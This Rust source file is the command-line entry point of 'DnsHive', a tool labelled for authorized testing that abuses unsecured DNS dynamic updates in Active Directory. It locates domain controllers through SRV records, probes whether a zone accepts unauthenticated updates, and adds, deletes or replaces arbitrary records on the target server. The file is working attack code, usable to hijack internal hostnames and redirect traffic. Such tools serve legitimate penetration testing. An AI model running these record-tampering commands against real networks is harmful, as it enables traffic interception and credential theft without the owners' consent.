// DnsHive — DNS discovery and dynamic-update abuse for Active Directory.
// FOR AUTHORIZED TESTING ONLY.
//
// Usage:
//   dnshive dns find-dcs -d DOMAIN [--nameserver IP]
//   dnshive dns duzdu get     --server IP --zone ZONE --name NAME
//   dnshive dns duzdu check   --server IP --zone ZONE
//   dnshive dns duzdu add     --server IP --zone ZONE --name NAME --value IP [--ttl N]
//   dnshive dns duzdu delete  --server IP --zone ZONE --name NAME [--value IP]
//   dnshive dns duzdu replace --server IP --zone ZONE --name NAME --value IP
//

use dnshive::discovery;
use dnshive::dnsmsg;
use anyhow::Result;
use clap::{Parser, Subcommand};

#[derive(Parser, Debug)]
#[command(name = "dnshive", version = "1.1.0",
          about = "DNS discovery and dynamic-update abuse for Active Directory (authorized testing only)")]
struct Cli {
    #[command(subcommand)]
    cmd: Cmd,
}

#[derive(Subcommand, Debug)]
enum Cmd {
    /// DNS features
    Dns {
        /// DNS server for all dns subcommands (IP[:port])
        #[arg(long, global = true)]
        nameserver: Option<String>,
        /// AD domain (used as the zone when --zone is omitted)
        #[arg(long, global = true)]
        domain: Option<String>,
        #[command(subcommand)]
        action: DnsCmd,
    },
}

#[derive(Subcommand, Debug)]
enum DnsCmd {
    /// Find all domain controllers (SRV records)
    #[command(name = "find-dcs")]
    FindDcs {
        #[arg(short = 'd', long)]
        domain: Option<String>,
        /// DNS server to query (default: system resolver)
        #[arg(long)]
        nameserver: Option<String>,
        /// Force TCP for SRV/A queries (networks that block UDP/53)
        #[arg(long)]
        tcp: bool,
        /// JSON output
        #[arg(long)]
        json: bool,
    },
    /// DNS unsecure zone dynamic update
    Duzdu {
        #[command(subcommand)]
        action: DuzduCmd,
    },
}

#[derive(clap::Args, Debug, Clone)]
struct DuzduOpts {
    #[arg(long)]
    server: Option<String>,
    #[arg(long)]
    zone: Option<String>,
    /// Record type (A, AAAA, CNAME, MX, TXT, NS, PTR, SRV)
    #[arg(long = "type", default_value = "A")]
    rtype: String,
    /// Record TTL in seconds for add/replace
    #[arg(long, default_value_t = 300)]
    ttl: u32,
    /// Force TCP transport (default: UDP with TCP retry on TC bit)
    #[arg(long)]
    tcp: bool,
    /// TSIG key name (requires --tsig-secret)
    #[arg(long = "tsig-key")]
    tsig_key: Option<String>,
    /// TSIG secret (base64)
    #[arg(long = "tsig-secret")]
    tsig_secret: Option<String>,
    /// TSIG algorithm
    #[arg(long = "tsig-alg", default_value = "hmac-sha256")]
    tsig_alg: String,
}

impl DuzduOpts {
    fn server(&self) -> &str {
        self.server.as_deref().unwrap_or("")
    }
    fn zone(&self) -> &str {
        self.zone.as_deref().unwrap_or("")
    }
    /// Fill missing --server/--zone from the global dns options.
    fn with_globals(mut self, nameserver: &Option<String>, domain: &Option<String>) -> Result<Self> {
        if self.server.is_none() {
            self.server = nameserver.clone();
        }
        if self.zone.is_none() {
            self.zone = domain.clone();
        }
        if self.server.is_none() {
            anyhow::bail!("--server (or dns --nameserver) is required");
        }
        if self.zone.is_none() {
            anyhow::bail!("--zone (or dns --domain) is required");
        }
        Ok(self)
    }
    fn rtype_code(&self) -> Result<u16> {
        dnsmsg::rtype_from_name(&self.rtype)
            .ok_or_else(|| anyhow::anyhow!("unsupported record type '{}'", self.rtype))
    }
    fn tsig_key(&self) -> Result<Option<dnsmsg::TsigKey>> {
        match (&self.tsig_key, &self.tsig_secret) {
            (Some(name), Some(secret)) => Ok(Some(dnsmsg::TsigKey {
                name: name.clone(),
                secret_b64: secret.clone(),
                alg: self.tsig_alg.clone(),
            })),
            (None, None) => Ok(None),
            _ => anyhow::bail!("--tsig-key and --tsig-secret must be given together"),
        }
    }
}

#[derive(Subcommand, Debug)]
enum DuzduCmd {
    /// Try an empty update and show the server rcode (NOERROR = updates allowed)
    Check {
        #[command(flatten)]
        opts: DuzduOpts,
    },
    /// Query records of the given type
    Get {
        #[command(flatten)]
        opts: DuzduOpts,
        #[arg(long)]
        name: String,
    },
    /// Add a record
    Add {
        #[command(flatten)]
        opts: DuzduOpts,
        #[arg(long)]
        name: String,
        #[arg(long)]
        value: String,
    },
    /// Delete record(s) of a name (or one specific value)
    Delete {
        #[command(flatten)]
        opts: DuzduOpts,
        #[arg(long)]
        name: String,
        #[arg(long)]
        value: Option<String>,
    },
    /// Delete then add (replace)
    Replace {
        #[command(flatten)]
        opts: DuzduOpts,
        #[arg(long)]
        name: String,
        #[arg(long)]
        value: String,
    },
}

fn fqdn(name: &str, zone: &str) -> String {
    let n = name.trim_end_matches('.');
    let z = zone.trim_end_matches('.');
    if n.eq_ignore_ascii_case(z)
        || n.to_lowercase().ends_with(&format!(".{}", z.to_lowercase()))
    {
        n.to_string()
    } else {
        format!("{}.{}", n, z)
    }
}

fn now_unix() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

async fn send_update(opts: &DuzduOpts, updates: &[dnsmsg::UpdateRr], what: &str) -> Result<()> {
    let id = discovery::rand_id();
    let mut msg = dnsmsg::build_update(id, opts.zone(), updates);
    if let Some(key) = opts.tsig_key()? {
        msg = dnsmsg::sign_message(&msg, &key, now_unix(), 300)?;
    }
    let (rcode, raw) = discovery::dns_exchange(opts.server(), &msg, opts.tcp).await?;
    let mut line = format!(
        "[{}] server={} zone={} -> rcode {} ({})",
        what,
        opts.server(),
        opts.zone(),
        rcode,
        dnsmsg::rcode_name(rcode)
    );
    if let Some(err) = dnsmsg::tsig_error_of(&raw) {
        if err != 0 {
            line.push_str(&format!(" TSIG {} ({})", err, dnsmsg::tsig_error_name(err)));
        }
    }
    println!("{}", line);
    Ok(())
}

#[tokio::main]
async fn main() -> Result<()> {
    let cli = Cli::parse();
    match cli.cmd {
        Cmd::Dns { nameserver, domain, action } => match action {
            DnsCmd::FindDcs { domain: d, nameserver: ns, tcp, json } => {
                let dom = d
                    .or(domain)
                    .ok_or_else(|| anyhow::anyhow!("--domain is required (or dns --domain)"))?;
                let server = ns.or(nameserver);
                println!("[*] searching domain controllers for {}", dom);
                let dcs = discovery::find_dcs_with(&dom, server.as_deref(), tcp).await?;
                if json {
                    let list: Vec<serde_json::Value> = dcs
                        .iter()
                        .map(|dc| serde_json::json!({
                            "fqdn": dc.fqdn, "port": dc.port, "ips": dc.ips
                        }))
                        .collect();
                    println!("{}", serde_json::to_string_pretty(&list)?);
                } else {
                    if dcs.is_empty() {
                        println!("[-] no DC found in the AD SRV records of {}", dom);
                    }
                    for dc in &dcs {
                        println!("[+] {:<40} port {:<5} {}", dc.fqdn, dc.port, dc.ips.join(", "));
                    }
                    println!("[+] {} domain controller(s)", dcs.len());
                }
            }
            DnsCmd::Duzdu { action } => match action {
                DuzduCmd::Check { opts } => {
                    let opts = opts.with_globals(&nameserver, &domain)?;
                    // An empty update: a secure server answers REFUSED/NOTAUTH,
                    // an unsecured one answers NOERROR.
                    send_update(&opts, &[], "check").await?;
                }
                DuzduCmd::Get { opts, name } => {
                    let opts = opts.with_globals(&nameserver, &domain)?;
                    let f = fqdn(&name, opts.zone());
                    let qtype = opts.rtype_code()?;
                    let (answers, raw) = discovery::dns_get_typed(opts.server(), &f, qtype, opts.tcp).await?;
                    if answers.is_empty() {
                        println!("[-] no {} record for {}", dnsmsg::type_name(qtype), f);
                    }
                    for rr in &answers {
                        println!("[+] {:<40} {:<6} {}", f, dnsmsg::type_name(rr.rtype), dnsmsg::format_rdata(&raw, rr));
                    }
                }
                DuzduCmd::Add { opts, name, value } => {
                    let opts = opts.with_globals(&nameserver, &domain)?;
                    let f = fqdn(&name, opts.zone());
                    let rtype = opts.rtype_code()?;
                    let rr = dnsmsg::update_add(&f, rtype, &value, opts.ttl)
                        .ok_or_else(|| anyhow::anyhow!("invalid {} value '{}'", opts.rtype, value))?;
                    send_update(&opts, &[rr], "add").await?;
                    println!("[*] added {} {} -> {} (ttl {})", f, opts.rtype, value, opts.ttl);
                }
                DuzduCmd::Delete { opts, name, value } => {
                    let opts = opts.with_globals(&nameserver, &domain)?;
                    let f = fqdn(&name, opts.zone());
                    let rtype = opts.rtype_code()?;
                    let rr = dnsmsg::update_delete_rr(&f, rtype, value.as_deref())
                        .ok_or_else(|| anyhow::anyhow!("invalid {} value", opts.rtype))?;
                    send_update(&opts, &[rr], "delete").await?;
                }
                DuzduCmd::Replace { opts, name, value } => {
                    let opts = opts.with_globals(&nameserver, &domain)?;
                    let f = fqdn(&name, opts.zone());
                    let rtype = opts.rtype_code()?;
                    let del = dnsmsg::update_delete_rr(&f, rtype, None)
                        .ok_or_else(|| anyhow::anyhow!("invalid record type"))?;
                    let add = dnsmsg::update_add(&f, rtype, &value, opts.ttl)
                        .ok_or_else(|| anyhow::anyhow!("invalid {} value '{}'", opts.rtype, value))?;
                    send_update(&opts, &[del, add], "replace").await?;
                    println!("[*] replaced {} with {} (ttl {})", f, value, opts.ttl);
                }
            },
        },
    }
    Ok(())
}
